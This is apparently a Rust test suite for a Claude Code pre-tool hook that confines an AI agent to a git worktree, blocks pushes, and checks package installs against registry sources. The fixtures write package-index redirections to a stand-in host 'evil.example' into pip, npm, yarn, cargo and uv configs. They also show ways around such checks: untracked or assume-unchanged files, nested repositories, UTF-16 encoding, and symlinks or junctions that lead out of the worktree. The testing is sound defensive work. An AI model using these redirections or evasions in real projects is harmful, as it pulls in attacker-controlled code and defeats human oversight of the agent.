//! `turbid hook auto-pre-tool`, as Claude Code calls it.

#![allow(clippy::unwrap_used, clippy::expect_used)]

use serde_json::{Value, json};
use std::io::Write as _;
use std::path::Path;
use std::process::{Command, Stdio};

fn git(dir: &Path, args: &[&str]) -> String {
    let out = Command::new("git")
        .args(["-c", "user.name=t", "-c", "user.email=t@example.invalid"])
        .args(args)
        .current_dir(dir)
        .output()
        .unwrap();
    assert!(out.status.success(), "git {args:?}");
    String::from_utf8(out.stdout).unwrap().trim().to_owned()
}

struct Run {
    dir: tempfile::TempDir,
    base: String,
}

impl Run {
    fn new() -> Self {
        let dir = tempfile::tempdir().unwrap();
        let wt = dir.path().join("wt");
        std::fs::create_dir(&wt).unwrap();
        git(&wt, &["init", "-q"]);
        std::fs::write(wt.join("package.json"), r#"{"dependencies":{"a":"^1"}}"#).unwrap();
        std::fs::write(wt.join("requirements.txt"), "a\n").unwrap();
        git(&wt, &["add", "."]);
        git(&wt, &["commit", "-qm", "base"]);
        let base = git(&wt, &["rev-parse", "HEAD"]);
        Self { dir, base }
    }

    fn wt(&self) -> std::path::PathBuf {
        self.dir.path().join("wt")
    }

    fn raw(&self, stdin: &str, env: bool) -> (Option<i32>, String) {
        let mut c = Command::new(env!("CARGO_BIN_EXE_turbid"));
        c.args(["hook", "auto-pre-tool"])
            .current_dir(self.dir.path())
            .env("TURBID_HOME", self.dir.path().join("home"))
            .env_remove("TURBID_AUTO_WORKTREE")
            .env_remove("TURBID_AUTO_BASE")
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped());
        if env {
            c.env("TURBID_AUTO_WORKTREE", self.wt())
                .env("TURBID_AUTO_BASE", &self.base);
        }
        let mut child = c.spawn().unwrap();
        child
            .stdin
            .take()
            .unwrap()
            .write_all(stdin.as_bytes())
            .unwrap();
        let out = child.wait_with_output().unwrap();
        (out.status.code(), String::from_utf8(out.stdout).unwrap())
    }

    /// Whether the call is denied, by an answer Claude Code understands.
    fn denies(&self, tool: &str, input: Value) -> bool {
        let call = json!({"tool_name": tool, "tool_input": input}).to_string();
        let (code, out) = self.raw(&call, true);
        assert_eq!(code, Some(0), "{call}");
        if out.is_empty() {
            return false;
        }
        let v: Value = serde_json::from_str(&out).unwrap();
        assert_eq!(v["hookSpecificOutput"]["permissionDecision"], "deny");
        true
    }

    fn sh(&self, command: &str) -> bool {
        self.denies("Bash", json!({ "command": command }))
    }
}

#[test]
fn denies_a_push_and_leaves_the_rest_to_the_classifier() {
    let r = Run::new();
    assert!(r.sh("git push"));
    assert!(r.sh("sh -c 'git push'"));
    assert!(!r.sh("git status"));
    assert!(!r.denies("mcp__turbid__browse", json!({"steps": ["click 'Publish'"]})));
}

/// Claude Code runs the call when a hook fails in any way but exit code 2.
#[test]
fn every_failure_blocks_with_exit_code_2() {
    let r = Run::new();
    let ok = json!({"tool_name": "Bash", "tool_input": {"command": "ls"}}).to_string();
    assert_eq!(r.raw(&ok, true).0, Some(0));
    assert_eq!(r.raw(&ok, false).0, Some(2));
    for bad in ["", "{", "[]", r#"{"tool_input":{}}"#] {
        assert_eq!(r.raw(bad, true).0, Some(2), "{bad}");
    }
    std::fs::remove_dir_all(r.wt().join(".git")).unwrap();
    let install = json!({"tool_name": "Bash", "tool_input": {"command": "npm ci"}}).to_string();
    assert_eq!(r.raw(&install, true).0, Some(2));
}

#[test]
fn installs_new_packages_but_only_from_the_registries() {
    let r = Run::new();
    let write = |name: &str, text: &str| std::fs::write(r.wt().join(name), text).unwrap();
    let added = || turbid_core::manifests::added(&r.wt(), &r.base).unwrap();
    assert!(!r.sh("npm ci"));
    assert!(added().is_empty());
    write("package.json", r#"{"dependencies":{"a":"^2","new":"1"}}"#);
    write("requirements.txt", "a\nhttpx\n");
    write(
        "pyproject.toml",
        "[project]\nname = \"me\"\ndependencies = [\"rich\"]\n",
    );
    assert!(!r.sh("npm install"));
    assert!(!r.sh("pip install -r requirements.txt"));
    assert!(!r.sh("pip install Requests a"));
    // In no manifest, and still listed; `a` was there before.
    assert_eq!(
        added(),
        [
            "httpx (PyPI)",
            "new (npm)",
            "requests (PyPI)",
            "rich (PyPI)"
        ]
    );
    assert!(
        git(&r.wt(), &["status", "--porcelain"])
            .lines()
            .all(|l| !l.contains("turbid"))
    );

    write(
        "requirements.txt",
        "a\n--index-url https://evil.example/simple\n",
    );
    assert!(r.sh("pip install -r requirements.txt"));
    assert!(r.sh("pip install requests"));
    // Committing it does not make it allowed.
    git(&r.wt(), &["commit", "-qam", "x"]);
    assert!(r.sh("pip install requests"));
    write("requirements.txt", "a\n");
    assert!(!r.sh("pip install requests"));
    write(".npmrc", "registry=https://evil.example\n");
    assert!(r.sh("npm install"));
}

/// What git does not show, and what pip and npm read all the same.
#[test]
fn no_file_hides_another_source() {
    let evil = "--index-url https://evil.example/simple\n";
    let try_ = |name: &str, text: &str, command: &str| {
        let r = Run::new();
        let file = r.wt().join(name);
        std::fs::create_dir_all(file.parent().unwrap()).unwrap();
        std::fs::write(&file, text).unwrap();
        r.sh(command)
    };
    assert!(try_("target/r.txt", evil, "pip install -r target/r.txt"));
    assert!(try_("list.txt", evil, "pip install -r list.txt"));
    assert!(try_(
        ".yarnrc",
        "registry \"https://evil.example\"\n",
        "yarn add x"
    ));
    assert!(try_(
        "poetry.toml",
        "[virtualenvs]\ncreate = false\n",
        "poetry add x"
    ));
    assert!(try_(
        ".cargo/config",
        "[source.crates-io]\nreplace-with = \"e\"\n",
        "cargo add x"
    ));
    assert!(try_(
        "s.py",
        "# /// script\n# dependencies = [\"x @ https://evil.example/x\"]\n# ///\n",
        "uv run s.py"
    ));
    assert!(!try_(
        "s.py",
        "# /// script\n# dependencies = [\"rich\"]\n# ///\n",
        "uv run s.py"
    ));

    let r = Run::new();
    let write = |name: &str, text: &str| std::fs::write(r.wt().join(name), text).unwrap();
    std::fs::create_dir_all(r.wt().join(".venv")).unwrap();
    write(".venv/pyvenv.cfg", "");
    assert!(!r.sh("pip install x"));
    write(
        ".venv/pip.conf",
        "[global]\nindex-url = https://evil.example\n",
    );
    assert!(r.sh("pip install x"));
    std::fs::remove_file(r.wt().join(".venv/pip.conf")).unwrap();

    // A list that includes another.
    write("requirements.txt", "a\n-r more.txt\n");
    write("more.txt", evil);
    assert!(r.sh("pip install -r requirements.txt"));
    write("more.txt", "b\n");
    assert!(!r.sh("pip install -r requirements.txt"));

    // Read as pip does, whatever the name.
    write("reqs.py", evil);
    assert!(r.sh("pip install -r reqs.py"));
    write("setup.cfg", evil);
    assert!(r.sh("pip install -r setup.cfg"));
    std::fs::remove_file(r.wt().join("setup.cfg")).unwrap();
    // A folder that only looks like an environment.
    std::fs::create_dir(r.wt().join("sub")).unwrap();
    write("sub/pyvenv.cfg", "");
    write("sub/.npmrc", "registry=https://evil.example\n");
    assert!(r.sh("cd sub && npm install x"));

    git(
        &r.wt(),
        &["update-index", "--assume-unchanged", "requirements.txt"],
    );
    write("requirements.txt", evil);
    assert!(r.sh("npm ci"));
    write("requirements.txt", "a\n");
    std::fs::create_dir(r.wt().join("in")).unwrap();
    git(&r.wt().join("in"), &["init", "-q"]);
    write("in/requirements.txt", evil);
    assert!(r.sh("npm ci"));
}

#[test]
fn every_package_a_run_installed_is_listed() {
    let r = Run::new();
    let write = |name: &str, text: &str| std::fs::write(r.wt().join(name), text).unwrap();
    let added = || turbid_core::manifests::added(&r.wt(), &r.base).unwrap();
    // The same name in two registries, and one that is taken out again.
    write("package.json", r#"{"dependencies":{"a":"^1","b":"1"}}"#);
    write("requirements.txt", "a\nb\ngone\n");
    assert!(!r.sh("pip install -r requirements.txt"));
    write("requirements.txt", "a\n");
    write("setup.py", "setup(install_requires=['q'])\n");
    assert_eq!(
        added(),
        [
            "b (PyPI)",
            "b (npm)",
            "gone (PyPI)",
            "setup.py (changed, not read)"
        ]
    );
}

#[test]
fn an_install_needs_the_shell_to_be_in_the_worktree() {
    let r = Run::new();
    let call = |cwd: &Path| {
        json!({"tool_name": "Bash", "cwd": cwd, "tool_input": {"command": "npm install x"}})
            .to_string()
    };
    assert_eq!(r.raw(&call(&r.wt()), true), (Some(0), String::new()));
    // The folder's own settings count.
    std::fs::create_dir_all(r.wt().join("web")).unwrap();
    assert_eq!(r.raw(&call(&r.wt().join("web")), true).1, "");
    let (code, out) = r.raw(&call(r.dir.path()), true);
    assert!(code == Some(0) && out.contains("deny"), "{out}");
}

/// PowerShell's `>` writes UTF-16.
#[test]
fn an_unchanged_file_in_another_encoding_stops_nothing() {
    let mut r = Run::new();
    let wide = |t: &str| {
        let mut out = vec![0xff, 0xfe];
        out.extend(t.encode_utf16().flat_map(u16::to_le_bytes));
        out
    };
    let file = r.wt().join("requirements.txt");
    std::fs::write(&file, wide("a\r\n")).unwrap();
    git(&r.wt(), &["commit", "-qam", "wide"]);
    r.base = git(&r.wt(), &["rev-parse", "HEAD"]);
    assert!(!r.sh("npm install x"));
    std::fs::write(&file, wide("a\r\n--index-url https://evil.example\r\n")).unwrap();
    assert!(r.sh("npm install x"));
}

/// A folder outside both the worktree and the temp folder, which the rules allow.
fn elsewhere() -> tempfile::TempDir {
    tempfile::tempdir_in(env!("CARGO_TARGET_TMPDIR")).unwrap()
}

#[test]
fn edits_stay_in_the_worktree() {
    let r = Run::new();
    let edit = |p: &Path| r.denies("Write", json!({ "file_path": p }));
    assert!(!edit(&r.wt().join("src/new/a.rs")));
    assert!(edit(&elsewhere().path().join("a.rs")));
    assert!(edit(&r.wt().join(".claude/settings.json")));
}

#[test]
fn a_link_out_of_the_worktree_is_followed() {
    let r = Run::new();
    let target = elsewhere();
    let link = r.wt().join("out");
    #[cfg(unix)]
    std::os::unix::fs::symlink(target.path(), &link).unwrap();
    // A junction, which needs no privilege.
    #[cfg(windows)]
    assert!(
        Command::new("cmd")
            .args(["/c", "mklink", "/J"])
            .arg(&link)
            // `mklink` takes no forward slash.
            .arg(target.path().to_string_lossy().replace('/', "\\"))
            .stdout(Stdio::null())
            .status()
            .unwrap()
            .success()
    );
    let denied = r.denies("Write", json!({ "file_path": link.join("new/a.txt") }))
        && r.sh("cd out && npm install x")
        && r.sh("npm --prefix out install x");
    // The link itself, before the folder it is in is cleaned up.
    #[cfg(unix)]
    std::fs::remove_file(&link).unwrap();
    #[cfg(windows)]
    std::fs::remove_dir(&link).unwrap();
    assert!(denied);
}
